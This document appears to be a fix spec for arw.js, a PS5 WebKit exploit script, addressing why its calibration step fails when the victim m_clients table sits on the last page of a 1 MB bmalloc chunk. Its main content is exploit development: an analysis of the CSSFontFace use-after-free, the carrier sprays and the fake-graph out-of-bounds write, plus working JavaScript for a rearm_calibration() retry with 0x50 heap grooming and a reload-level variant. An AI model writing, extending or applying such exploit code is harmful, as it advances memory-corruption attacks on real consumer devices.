# Fix spec: INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY (arw.js calibration)

READ-ONLY analysis. Operator applies + tests on-console. Do NOT fire.
File under analysis: `galberik-userland/document/en/ps5/src/webkit/arw.js`.

---

## TL;DR decision

- The chunk-boundary check is **CORRECT, not a false-negative**. **Do NOT relax/widen it** — proof in §3/§4. Relaxing would let the OOB write land in a *different* 1 MB bmalloc chunk than the fake graph → wrong-memory corruption → panic.
- The literal "re-spray the carriers + re-check" retry is a **no-op** as the code stands: `victim_table` is immutable within a page load (proof in §5). A retry only helps if it re-arms a **fresh FontFace lifecycle** (new `m_clients` allocation).
- **Recommended fix = bounded in-page RE-ARM retry** that, on this verdict, grooms the `0x50` size class, tears down the one-shot latches, re-runs `init_fontface()` + re-triggers, up to N times before the terminal verdict. Exact anchors + the full state-reset block in §6. Lower-risk reload-level variant in §7.

---

## 1. The emitting code

`run_calibration()` begins at line 1138. The verdict is emitted at 1157-1162:

```js
1157  const page0 = page_base_of(victim_table) + PAGE_SIZE;
1158  const real_chunk = victim_table - (victim_table % CHUNK_SIZE);
1159  if (page0 >= real_chunk + CHUNK_SIZE) {
1160    verdict('INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY|victimTable=0x' + hex64(victim_table) + '|page0=0x' + hex64(page0), 'fail');
1161    return;
1162  }
```

Constants (lines 48-49): `PAGE_SIZE = 0x4000`, `CHUNK_SIZE = 0x100000` (64 pages per chunk).
`page_base_of` (285-287): `x - (x % 0x4000)`.

---

## 2. What "target chunk boundary" requires

- `page0 = page_base_of(victim_table) + 0x4000` = the page **immediately after** the victim `m_clients` table's own page. The victim table sits in `page0 - PAGE` (one page below page0). The fake graph / packed data lives at and above `page0`:
  - `make_phase_plan` (288-335): `packed_properties = page0 + 0xa0 + …`, `packed_source = page0 + 0xa0 + …`, and the 12 graph cells `all_bases[0..11]` are addressed by `grid_addr(o) = page0 - 2*PAGE + floor(o/204)*PAGE + (o%204)*80`, where ordinal 408 = slot 0 of `page0`.
- The check fails iff `page0 >= real_chunk + CHUNK_SIZE`. Reduce it: let `r = victim_table % 0x100000` (offset in chunk). `page0_offset = (r - r%0x4000) + 0x4000`. Fails iff `r >= 0xFC000`, i.e. **victim landed in the LAST 0x4000 page of its 1 MB chunk**, so `page0` is the first page of the **next** chunk.

So the required layout is simply: *the victim table and `page0` must be in the same 1 MB bmalloc chunk.* The thenable-time guard already enforces the two companion halves of this at 752-760:

```js
752  const s_low = string_plan.alloc_base < chunk;      // graph must not start below chunk base
753  const d_low = dash_plan.alloc_base < chunk;
754  const s_high = string_last > page0 + PAGE_SIZE;     // graph must not spill past page0's page
755  const d_high = dash_last > page0 + PAGE_SIZE;
...  if (s_low || d_low || s_high || d_high) { ... early_error = 'THENABLE_STAGE_BOUNDS'; }
```

The 1157-1162 check is the **missing third guard**: `page0` itself must be in-chunk. All three enforce the identical invariant — single-chunk residence of {victim page, page0}.

---

## 3. Why it is NOT a false-negative (relaxing is unsafe)

bmalloc only guarantees virtual contiguity **within** a 1 MB chunk; adjacent chunks are independent allocations and are not guaranteed to be adjacent in VA, nor to hold the sprayed graph. When the victim is in the last page:

- The forward write from the corrupted `m_clients` HashSet lands at `page0 + 0xa0` (the calibration slot) and the derived fake `StyleProperties`/graph pointers (`packed_properties`, `packed_source`, `all_bases`) are all computed as `page0 + …`.
- But `page0` is the first page of the **next chunk**, which the spray did **not** place the graph into (the graph cells were placed relative to the victim's chunk). So those addresses point at unrelated heap in a foreign chunk.
- Firing there writes attacker-controlled graph/packed data over whatever bmalloc happens to have at `0x…c00000+`, and the subsequent read-back/pivot dereferences garbage → **kernel-path corruption / panic**, not a controlled primitive.

Hence any widening (accepting a last-page victim) trades a clean safe-miss for a panic. **Reject option B.**

---

## 4. Why it fires so often (root cause)

`host.log` evidence — every failure is in the last page of the *same* chunk `0x1001b00000`:

```
victimTable=0x1001bfc0b0  page0=0x1001c00000   (offset 0xfc0b0)
victimTable=0x1001bfc060  page0=0x1001c00000   (offset 0xfc060)
victimTable=0x1001bfff30  page0=0x1001c00000   (offset 0xfff30)
victimTable=0x1001bfc240  page0=0x1001c00000   (offset 0xfc240)
```

Passing runs land in chunk interiors (`WINNER_SCAN` lines):
`t=0x1001be41a0` (offset 0xe41a0) and `t=0x1001a0be40` (offset 0x0be40) → calibration proceeds.

So the outcome is a per-load lottery on *which* `0x50` cell the font machinery's `m_clients` table gets. Under pressure the `0x50` free list repeatedly serves the **tail** of the nearly-full chunk `0x1001b00000`, pinning the victim into its last page. That is a genuine bad heap layout, not a check artifact — consistent with the memo's "does not recover well even after cold boot": the `0x50` class deterministically re-serves that tail.

---

## 5. Why a naive carrier re-spray retry is a no-op

`victim_table` is the dangling `m_clients` HashSet-table pointer **inside the single freed `CSSFontFace`** (`probe_face`, created once at 687 and added to `document.fonts` at 686-687). The 2000 `make_face_carrier` ArrayBuffers (633-640, sprayed at 721) are `ArrayBuffer(192)` (0xC0) windows that merely **alias** that one freed 0xC0 cell:

```js
633  function make_face_carrier(id) {
634    const ab = new ArrayBuffer(192), v = new Uint8Array(ab);
...
636    carrier_views[carrier_fill] = v;  // reads back the dangling CSSFontFace
```

`WINNER_SCAN` always reports `n=1` (exactly one carrier reclaims a non-zero table). Re-running the carrier spray re-reads the **same** dangling pointer → the same `victim_table`. A retry that does not create a **new** `CSSFontFace` (new `document.fonts.load` + fresh `@font-face`, which allocates a new `m_clients` 0x50 table at a new address) re-checks an identical bad value forever. This is why the retry MUST re-arm the whole FontFace lifecycle (§6), not just re-spray.

---

## 6. Fix (option A, correct form): bounded in-page RE-ARM retry

### 6.1 New globals (add beside the latches at 141-155)

```js
let cal_attempts = 0;
const MAX_CAL_ATTEMPTS = 6;      // 6 fresh lottery draws; tune on-console
const cal_groom = [];            // 0x50-class fillers kept LIVE across attempts
```

### 6.2 Hook the verdict site (replace 1159-1162)

```js
  if (page0 >= real_chunk + CHUNK_SIZE) {
    beacon('CAL_CHUNK_RETRY', 'attempt=' + cal_attempts + '|victimTable=0x' + hex64(victim_table) + '|page0=0x' + hex64(page0));
    if (cal_attempts < MAX_CAL_ATTEMPTS && rearm_calibration()) return;   // re-arm; new lottery draw
    verdict('INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY|victimTable=0x' + hex64(victim_table) + '|page0=0x' + hex64(page0) + '|attempts=' + cal_attempts, 'fail');
    return;
  }
```

### 6.3 `rearm_calibration()` — the re-spray + state reset

Place after `run_calibration` (≈ line 1187). This is the ONLY place calibration state resets; it must reset **every** one-shot latch and every victim-derived field, clear the `const` spray arrays in place, groom the `0x50` tail with retained fillers, then re-run setup + trigger.

```js
function rearm_calibration() {
  if (terminal) return false;
  cal_attempts++;

  // (a) Drop the dangling CSSFontFace so its 0xC0 cell + its 0x50 m_clients
  //     table are freed, then force fresh 0x50 cells to occupy the stuck chunk
  //     tail so the NEXT m_clients allocation advances into a fresh chunk.
  try { if (probe_face) document.fonts.delete(probe_face); } catch (e) {}
  probe_face = null;
  // keep fillers LIVE (do not reuse the freed tail cell): 0x50 class = 60 chars.
  for (let g = 0; g < 4096; g++) {                 // ~ one chunk of 0x50 cells; tune
    const f = new Array(STRING_CHAR_COUNT);
    for (let c = 0; c < STRING_CHAR_COUNT; c++) f[c] = 0x41 + (c & 15);
    cal_groom.push(String.fromCharCode.apply(null, f));
  }
  collect_garbage();

  // (b) Reset victim-derived state (everything run_calibration/scan consumed).
  for (let i = 0; i < carrier_fill; i++) carrier_views[i] = null;
  carrier_fill = 0;
  spray_strings.length = 0;
  stage_strings = [];
  carrier_contexts.length = 0;    // init_fontface re-pushes 1700 contexts
  control_views.length = 0;       // init_fontface re-pushes 8 controls
  font_sets.length = 0;           // init_fontface re-pushes 3 sets
  winner = -1; winner_view = null; target = null; loaded_faces = null; victim_table = 0;
  early_winner = -1; early_real_table = 0; early_wrapper = 0;
  early_plans = null; early_error = '';
  early_string_index = EARLY_STRING_INDEX; early_dash_index = EARLY_DASH_INDEX;
  winner_scan_early[0] = -1; winner_scan_late[0] = -1;

  // (c) Reset the one-shot latches so the FontFace path runs again.
  started = false; scan_started = false; resolved = false;
  then_getter_fired = false; then_job_executed = false;

  // (d) Rebuild setup (re-installs the FontFace.prototype.then override,
  //     recreates probe_face + font sets) and re-trigger.
  if (!init_fontface()) return false;   // init_fontface() is 643-872
  setTimeout(start_exploit, 16);        // start_exploit at 2269
  return true;
}
```

### 6.4 Why this is safe and correct

- It never accepts a last-page victim — the 1157-1159 check still gates every attempt; only a victim with `page0` in-chunk proceeds. No relaxation.
- It changes `victim_table` legitimately: `init_fontface()` creates a **new** `FontFace` (687) and `start_exploit` issues a **new** `document.fonts.load` (2282 region), so a new `CSSFontFace`/`m_clients` 0x50 table is allocated at a new address — the only lever that moves the victim (§5).
- The retained `cal_groom` fillers occupy the stuck `0x50` tail so the fresh `m_clients` table is biased toward a chunk interior; without retention, bmalloc LIFO could hand back the identical freed tail cell and reproduce the same bad victim.
- State reset is exhaustive: the three `const` spray arrays are emptied in place (not reassigned, preserving the bindings `init_fontface` pushes into), and all latches/`early_*`/`winner_scan_*` are reset to their initial values (compare 134-155).

### 6.5 Risk / tuning notes

- Each attempt re-runs `init_fontface`'s 1700-canvas loop (643-672) + 2000-carrier + 1700-string spray, i.e. it **adds** heap pressure. Keep `MAX_CAL_ATTEMPTS` small (4-6) and watch for new `THENABLE_STAGE_BOUNDS` / allocation failures under the extra pressure.
- `cal_groom` burst size (4096) is a starting guess for "one chunk of 0x50 cells". Tune via the `CAL_CHUNK_RETRY` beacon: if attempt N still reports a last-page `victimTable` in the *same* chunk, increase the burst; if later attempts drift into a *new* stuck chunk, the groom is too large.
- `fail_after(300000)` is re-armed by each `init_fontface` call; acceptable, but if attempts stack, consider arming it only on the first setup.

---

## 7. Lower-risk alternative: reload-level retry + pre-load 0x50 groom

If multiplying in-page pressure (§6.5) proves fragile on 14.00, prefer a **fresh-page** retry — same correctness (new `CSSFontFace` each load), zero accumulated pressure, clean globals:

1. In `arw_main` (2348) / before `start_exploit`, unconditionally allocate and retain a tunable `0x50` groom burst (same filler as §6.3a) **before** the first `init_fontface()`/font load, so the `m_clients` table is biased into a chunk interior on the very first try.
2. Have the native shell reload the webview on the specific verdict string `INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY` (the shell already drives reloads; `verdict()` at 2228-2234 already sets the `SETUP MISS … reload to retry` status), bounded to N reloads, increasing the groom burst each reload (pass via `globalThis` / query param).

This keeps arw.js changes to a single pre-load groom + keeping it live, and moves the bounded loop to the shell where state is reset by the page itself.

---

## 8. Operator verification checklist (on-console; never auto-fire)

- Confirm each retry draws a **new** victim: successive `CAL_CHUNK_RETRY` / `WINNER` beacons must show **different** `victimTable` values, and `page0` leaving `0x…c00000`.
- Confirm a passing draw lands in a chunk interior (offset `< 0xFC000`) and that `CAL_DERIVED` / `SPLIT_TARGET` then emit as before.
- Confirm no new `THENABLE_STAGE_BOUNDS` appears under the added groom pressure.
- Confirm the fillers are retained (no drop in `cal_groom.length`) and that freeing them only happens after a terminal verdict.
- The chunk-boundary check itself is unchanged in meaning — a last-page victim is still never fired; only the response to it (retry vs immediate terminal) changes.
